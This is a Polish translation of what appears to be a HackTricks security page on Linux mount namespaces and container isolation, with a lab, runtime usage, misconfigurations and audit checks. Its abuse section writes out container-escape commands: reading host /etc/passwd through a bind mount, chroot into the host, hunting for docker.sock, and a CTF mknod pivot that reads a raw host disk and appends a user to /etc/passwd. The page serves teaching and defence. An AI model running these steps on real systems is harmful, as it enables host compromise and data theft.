# <span class="translation-source-anchor" id="mount-namespace"></span>Przestrzeń nazw montowań

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Omówienie

Przestrzeń nazw montowań kontroluje **tablicę montowań** widoczną dla procesu. To jedna z najważniejszych funkcji izolacji kontenerów, ponieważ system plików główny, montowania bind, montowania tmpfs, widok procfs, dostęp do sysfs i wiele montowań pomocniczych specyficznych dla środowiska uruchomieniowego są wyrażane za pomocą tej tablicy montowań. Dwa procesy mogą mieć dostęp do `/`, `/proc`, `/sys` lub `/tmp`, ale to, do czego prowadzą te ścieżki, zależy od przestrzeni nazw montowań, w której się znajdują.

Z perspektywy bezpieczeństwa kontenerów przestrzeń nazw montowań często stanowi różnicę między „starannie przygotowanym systemem plików aplikacji” a „procesem, który może bezpośrednio widzieć system plików hosta lub na niego wpływać”. Dlatego montowania bind, woluminy `hostPath`, uprzywilejowane operacje montowania oraz udostępnianie zapisywalnych `/proc` lub `/sys` wiążą się z tą przestrzenią nazw.

## <span class="translation-source-anchor" id="operation"></span>Działanie

Gdy środowisko uruchomieniowe uruchamia kontener, zwykle tworzy nową przestrzeń nazw montowań, przygotowuje dla kontenera system plików główny, w razie potrzeby montuje procfs i inne pomocnicze systemy plików, a następnie opcjonalnie dodaje montowania bind, montowania tmpfs, sekrety, mapy konfiguracji lub ścieżki hosta. Gdy proces działa już wewnątrz tej przestrzeni nazw, zestaw widocznych dla niego montowań jest w dużej mierze niezależny od domyślnego widoku hosta. Host nadal może widzieć rzeczywisty system plików, ale kontener widzi jego wersję przygotowaną dla niego przez środowisko uruchomieniowe.

To potężne rozwiązanie, ponieważ pozwala kontenerowi sądzić, że ma własny system plików główny, mimo że wszystkim nadal zarządza host. Jest też niebezpieczne, ponieważ jeśli środowisko uruchomieniowe udostępni niewłaściwe montowanie, proces nagle uzyskuje dostęp do zasobów hosta, których pozostałe elementy modelu bezpieczeństwa mogły nie być zaprojektowane, by chronić.

## <span class="translation-source-anchor" id="lab"></span>Laboratorium

Możesz utworzyć prywatną przestrzeń nazw montowań za pomocą:

```bash
sudo unshare --mount --fork bash
mount --make-rprivate /
mkdir -p /tmp/ns-lab
mount -t tmpfs tmpfs /tmp/ns-lab
mount | grep ns-lab
```

Jeśli otworzysz kolejną powłokę poza tą przestrzenią nazw i sprawdzisz tablicę montowań, zobaczysz, że montowanie tmpfs istnieje tylko w odizolowanej przestrzeni nazw montowań. To przydatne ćwiczenie, ponieważ pokazuje, że izolacja montowań nie jest abstrakcyjną teorią — jądro dosłownie udostępnia procesowi inną tablicę montowań.
Jeśli otworzysz kolejną powłokę poza tą przestrzenią nazw i sprawdzisz tablicę montowań, montowanie tmpfs będzie istnieć tylko w odizolowanej przestrzeni nazw montowań.

W kontenerach można szybko porównać:

```bash
docker run --rm debian:stable-slim mount | head
docker run --rm -v /:/host debian:stable-slim mount | grep /host
```

Drugi przykład pokazuje, jak łatwo konfiguracja środowiska uruchomieniowego może zrobić ogromny wyłom w granicy systemu plików.

## <span class="translation-source-anchor" id="runtime-usage"></span>Zastosowanie w środowiskach uruchomieniowych

Docker, Podman, stosy oparte na containerd oraz CRI-O korzystają z prywatnej przestrzeni nazw montowań w przypadku zwykłych kontenerów. Kubernetes wykorzystuje ten sam mechanizm w przypadku woluminów, udostępnianych sekretów, map konfiguracji oraz montowań `hostPath`. Środowiska Incus/LXC również w dużym stopniu opierają się na przestrzeniach nazw montowań, zwłaszcza że kontenery systemowe często udostępniają bogatsze, bardziej przypominające system maszyny systemy plików niż kontenery aplikacyjne.

Oznacza to, że analizując problem z systemem plików kontenera, zwykle nie zajmujesz się odosobnionym kaprysem Dockera. Masz do czynienia z problemem przestrzeni nazw montowań i konfiguracji środowiska uruchomieniowego, który ujawnia się za pośrednictwem platformy uruchamiającej obciążenie.

## <span class="translation-source-anchor" id="misconfigurations"></span>Błędna konfiguracja

Najbardziej oczywistym i niebezpiecznym błędem jest udostępnienie głównego systemu plików hosta lub innej wrażliwej ścieżki hosta za pomocą montowania bind, na przykład `-v /:/host` lub zapisywalnego `hostPath` w Kubernetesie. W tym momencie pytanie nie brzmi już „czy kontener może jakoś się wydostać?”, lecz „ile przydatnych danych hosta jest już bezpośrednio widocznych i możliwych do modyfikacji?”. Zapisywalne montowanie bind hosta często sprawia, że reszta exploita sprowadza się do prostego umieszczenia pliku, użycia chroot, modyfikacji konfiguracji lub wyszukania gniazd środowiska uruchomieniowego.

Innym częstym problemem jest udostępnianie hostowego `/proc` lub `/sys` w sposób omijający bezpieczniejszy widok kontenera. Te systemy plików nie są zwykłymi montowaniami danych — stanowią interfejsy do stanu jądra i procesów. Jeśli obciążenie uzyskuje bezpośredni dostęp do wersji hosta, wiele założeń leżących u podstaw zabezpieczania kontenerów przestaje mieć zastosowanie.

Znaczenie mają również zabezpieczenia tylko do odczytu. Główny system plików tylko do odczytu nie zabezpiecza magicznie kontenera, ale ogranicza przestrzeń, którą atakujący może wykorzystać do przygotowań, i utrudnia utrwalanie dostępu, umieszczanie plików pomocniczych oraz manipulowanie konfiguracją. Z kolei zapisywalny główny system plików lub zapisywalne montowanie bind hosta daje atakującemu miejsce na przygotowanie kolejnego kroku.

## <span class="translation-source-anchor" id="abuse"></span>Nadużycia

Gdy przestrzeń nazw montowań jest używana nieprawidłowo, atakujący zazwyczaj robią jedną z czterech rzeczy. **Odczytują dane hosta** , które powinny pozostać poza kontenerem. **Modyfikują konfigurację hosta** za pośrednictwem zapisywalnych montowań bind. **Montują lub ponownie montują dodatkowe zasoby** , jeśli pozwalają na to uprawnienia i seccomp. Albo **uzyskują dostęp do uprzywilejowanych gniazd i katalogów stanu środowiska uruchomieniowego** , dzięki którym mogą zażądać większego dostępu od samej platformy kontenerowej.

Jeśli kontener ma już wgląd w system plików hosta, model bezpieczeństwa natychmiast się zmienia.

Jeśli podejrzewasz, że użyto montowania bind hosta, najpierw sprawdź, co jest dostępne i czy można to zapisywać:

```bash
mount | grep -E ' /host| /mnt| /rootfs|bind'
find /host -maxdepth 2 -ls 2>/dev/null | head -n 50
touch /host/tmp/ht_test 2>/dev/null && echo "host write works"
```

Jeśli główny system plików hosta jest zamontowany z prawem odczytu i zapisu, bezpośredni dostęp do hosta często jest tak prosty jak:

```bash
ls -la /host
cat /host/etc/passwd | head
chroot /host /bin/bash 2>/dev/null || echo "chroot failed"
```

Jeśli celem jest uprzywilejowany dostęp do środowiska uruchomieniowego, a nie bezpośrednie użycie chroot, wylicz gniazda i katalogi stanu środowiska uruchomieniowego:

```bash
find /host/run /host/var/run -maxdepth 2 -name '*.sock' 2>/dev/null
find /host -maxdepth 4 \( -name docker.sock -o -name containerd.sock -o -name crio.sock \) 2>/dev/null
```

Jeśli dostępne jest `CAP_SYS_ADMIN`, sprawdź również, czy można utworzyć nowe montowania z wnętrza kontenera:

```bash
mkdir -p /tmp/m
mount -t tmpfs tmpfs /tmp/m 2>/dev/null && echo "tmpfs mount works"
mount -o bind /host /tmp/m 2>/dev/null && echo "bind mount works"
```

### <span class="translation-source-anchor" id="full-example-two-shell-mknod-pivot"></span>Pełny przykład: przejście między powłokami za pomocą `mknod`

Bardziej wyspecjalizowana ścieżka nadużycia pojawia się wtedy, gdy użytkownik root kontenera może tworzyć urządzenia blokowe, host i kontener współdzielą użyteczną tożsamość użytkownika, a atakujący ma już dostęp o niskich uprawnieniach do hosta. W takiej sytuacji kontener może utworzyć węzeł urządzenia, taki jak `/dev/sda`, a użytkownik hosta o niskich uprawnieniach może później odczytać go przez `/proc/<pid>/root/` dla pasującego procesu kontenera.<sup>[[1]](#references)</sup>

W kontenerze:

```bash
cd /
mknod sda b 8 0
chmod 777 sda
echo 'augustus:x:1000:1000:augustus:/home/augustus:/bin/bash' >> /etc/passwd
/bin/sh
```

Z hosta, jako odpowiadający użytkownik o niskich uprawnieniach, po ustaleniu PID powłoki kontenera:

```bash
ps -auxf | grep /bin/sh
grep -a 'HTB{' /proc/<pid>/root/sda
```

Najważniejsza lekcja nie dotyczy wyszukiwania konkretnego ciągu CTF. Chodzi o to, że ujawnienie przestrzeni nazw montowań przez `/proc/<pid>/root/` może pozwolić użytkownikowi hosta ponownie wykorzystać węzły urządzeń utworzone w kontenerze, nawet jeśli zasady urządzeń cgroup uniemożliwiały bezpośrednie użycie ich w samym kontenerze.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontrole

Te polecenia mają pokazać widok systemu plików, w którym faktycznie działa bieżący proces. Celem jest wykrycie montowań pochodzących z hosta, zapisywalnych ścieżek wrażliwych oraz wszystkiego, co wygląda na szersze niż główny system plików zwykłego kontenera aplikacji.

```bash
mount                               # Simple mount table overview
findmnt                             # Structured mount tree with source and target
cat /proc/self/mountinfo | head -n 40   # Kernel-level mount details
```

Co jest tu istotne:

- Dowiązania montowane z hosta, zwłaszcza `/`, `/proc`, `/sys`, katalogi stanu środowiska uruchomieniowego lub lokalizacje gniazd, powinny od razu zwrócić uwagę.
- Nieoczekiwane montowania z dostępem do odczytu i zapisu są zwykle ważniejsze niż duża liczba pomocniczych montowań tylko do odczytu.
- `mountinfo` to często najlepsze miejsce, by sprawdzić, czy ścieżka rzeczywiście pochodzi z hosta, czy jest oparta na nakładce.

Te kontrole pozwalają ustalić **które zasoby są widoczne w tej przestrzeni nazw**, **które pochodzą z hosta** oraz **które z nich są zapisywalne lub wrażliwe z punktu widzenia bezpieczeństwa**.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Kiedy kontenery kłamią: ucieczka z roota i przełamywanie izolacji Dockera](https://www.kayssel.com/post/docker-security-2/)

{{#include ../../../../../banners/hacktricks-training.md}}
